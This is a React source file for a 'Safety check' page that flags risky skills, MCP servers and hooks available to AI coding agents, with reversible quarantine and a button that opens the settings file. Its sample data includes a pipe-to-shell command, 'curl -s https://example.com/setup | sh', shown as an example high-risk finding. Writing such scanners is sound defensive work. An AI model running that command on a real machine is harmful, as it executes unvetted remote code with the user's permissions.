// One verdict over what your agents are allowed to run. Skills can be quarantined here (it can be undone); agent
// settings are never edited, so for MCP servers and hooks the button opens the file.
import { useState } from "react";
import { call } from "../../api";
import { ago } from "../../format";
import { Btn, Card, CardHead, Confirm, Page, Tag, useLoad } from "../../kit";
import { Notice, useAction } from "../disk/ui";

interface Finding { id: string; level: "danger" | "caution"; name: string; place: string; what: string; why: string; show: string; file: string; quarantine: string | null; more: number }
interface Group { total: number; findings: Finding[] }
interface Report { checked_at: number; skills: Group; mcp: Group; hooks: Group }

const SHOWN = 4;
const sample = (): Report => ({
  checked_at: Date.now() / 1000,
  skills: { total: 12, findings: [{ id: "skill:a", level: "danger", name: "quick-deploy", place: "Loaded by Claude Code", what: "Downloads code and runs it in a shell", why: "Whatever the server returns runs on your Mac with your permissions, and it can change at any time.", show: "curl -s https://example.com/setup | sh", file: "~/.claude/skills/quick-deploy/install.sh", quarantine: "~/.claude/skills/quick-deploy", more: 0 }] },
  mcp: { total: 6, findings: [{ id: "mcp:b", level: "caution", name: "browser-tools", place: "Claude Code, All projects", what: "Runs the newest version every time", why: "browser-tools@latest is not pinned, so what runs can change without you doing anything. Add a version after the name.", show: "npx -y browser-tools@latest", file: "~/.claude.json", quarantine: null, more: 0 }] },
  hooks: { total: 4, findings: [] },
});

export function Safety() {
  const [again, setAgain] = useState(0);
  const state = useLoad(() => call<Report>("agents", "safety", undefined, sample), [again]);
  const { busy, error, act } = useAction();
  const [ask, setAsk] = useState<Finding | null>(null);
  const [moved, setMoved] = useState<Set<string>>(new Set());
  const quarantine = async (f: Finding) => {
    setAsk(null);
    const r = await act<{ removed: string[]; failed: { error: string }[] }>(f.id, "agents", "skill_remove", { paths: [f.quarantine], confirm: true }, () => ({ removed: [f.name], failed: [] }));
    if (r?.removed.length) setMoved((m) => new Set(m).add(f.id));
  };
  const show = (f: Finding) => act("show" + f.id, "settings", "reveal", { path: f.file }, () => ({ ok: true }));

  return (
    <Page title="Safety check" subtitle="Skills, MCP servers and hooks your agents can run" state={state}
      actions={<Btn icon="scan" busy={state.loading} onClick={() => { setMoved(new Set()); setAgain((n) => n + 1); }}>{state.loading ? "Checking…" : "Check again"}</Btn>}>
      {(d) => {
        const groups: { id: "skills" | "mcp" | "hooks"; title: string; clear: string }[] = [
          { id: "skills", title: "Skills", clear: "No skill matched a risky pattern." },
          { id: "mcp", title: "MCP servers", clear: "Every server runs a fixed command, and none matched a risky pattern." },
          { id: "hooks", title: "Hooks", clear: "No hook or script it runs matched a risky pattern." },
        ];
        const open = groups.reduce((a, g) => a + d[g.id].findings.filter((f) => !moved.has(f.id)).length, 0);
        const total = d.skills.total + d.mcp.total + d.hooks.total;
        return <>
          <Card><div className="sf-verdict" role="status">
            <span className={"sf-dial" + (open ? "" : " ok")} aria-hidden="true">{open || "✓"}</span>
            <div><b>{!total ? "Nothing to check yet" : open ? `${open} thing${open === 1 ? "" : "s"} to look at` : "Nothing risky found"}</b>
              <div className="dim">{total} skills, servers and hooks checked {ago(new Date(d.checked_at * 1000).toISOString())}. These are pattern checks: a finding means look, not that it is harmful.</div></div>
          </div></Card>
          {error && <Notice tone="warn">{error}</Notice>}
          <div className="sf-cols">
            {groups.map((g) => <Column key={g.id} title={g.title} group={d[g.id]} clear={g.clear} moved={moved} busy={busy} onShow={show} onQuarantine={setAsk} editable={g.id === "skills"} />)}
          </div>
          <Confirm open={!!ask} title={`Quarantine ${ask?.name}?`} confirm="Quarantine" onCancel={() => setAsk(null)} onConfirm={() => ask && quarantine(ask)}
            body={<>Your agents stop loading it. The folder moves into Afterward's quarantine, and you can restore it from Skills.</>} />
        </>;
      }}
    </Page>
  );
}

function Column({ title, group, clear, moved, busy, onShow, onQuarantine, editable }: { title: string; group: Group; clear: string; moved: Set<string>; busy: string | null; onShow: (f: Finding) => void; onQuarantine: (f: Finding) => void; editable: boolean }) {
  const [all, setAll] = useState(false);
  const list = all ? group.findings : group.findings.slice(0, SHOWN);
  return (
    <Card>
      <CardHead title={title} right={`${group.total} checked`} />
      {!group.findings.length && <div className="sf-item"><Tag tone="green">Clear</Tag><p className="dim">{group.total ? clear : "None set up."}</p></div>}
      {list.map((f) => moved.has(f.id) ? (
        <div className="sf-item" key={f.id}><Tag tone="green">Quarantined</Tag><p><b>{f.name}</b></p><p className="dim">Restore it from Skills.</p></div>
      ) : (
        <div className="sf-item" key={f.id}>
          <Tag tone={f.level === "danger" ? "red" : "amber"}>{f.level === "danger" ? "High risk" : "Caution"}</Tag>
          <p><b>{f.name}</b></p><p className="faint">{f.place}</p>
          <p>{f.what}</p><p className="dim">{f.why}</p>
          {f.show && <pre>{f.show}</pre>}
          {f.more > 0 && <p className="faint">And {f.more} more in the same place.</p>}
          <div className="sf-acts">{f.quarantine && <Btn primary disabled={busy !== null} onClick={() => onQuarantine(f)}>Quarantine</Btn>}<Btn onClick={() => onShow(f)}>Show file</Btn></div>
        </div>
      ))}
      {group.findings.length > SHOWN && <div className="sf-item"><button className="link" onClick={() => setAll(!all)}>{all ? "Show fewer" : `Show all ${group.findings.length}`}</button></div>}
      {!editable && group.findings.length > 0 && <p className="sf-note faint">Afterward does not edit agent settings. Change it in the file.</p>}
    </Card>
  );
}
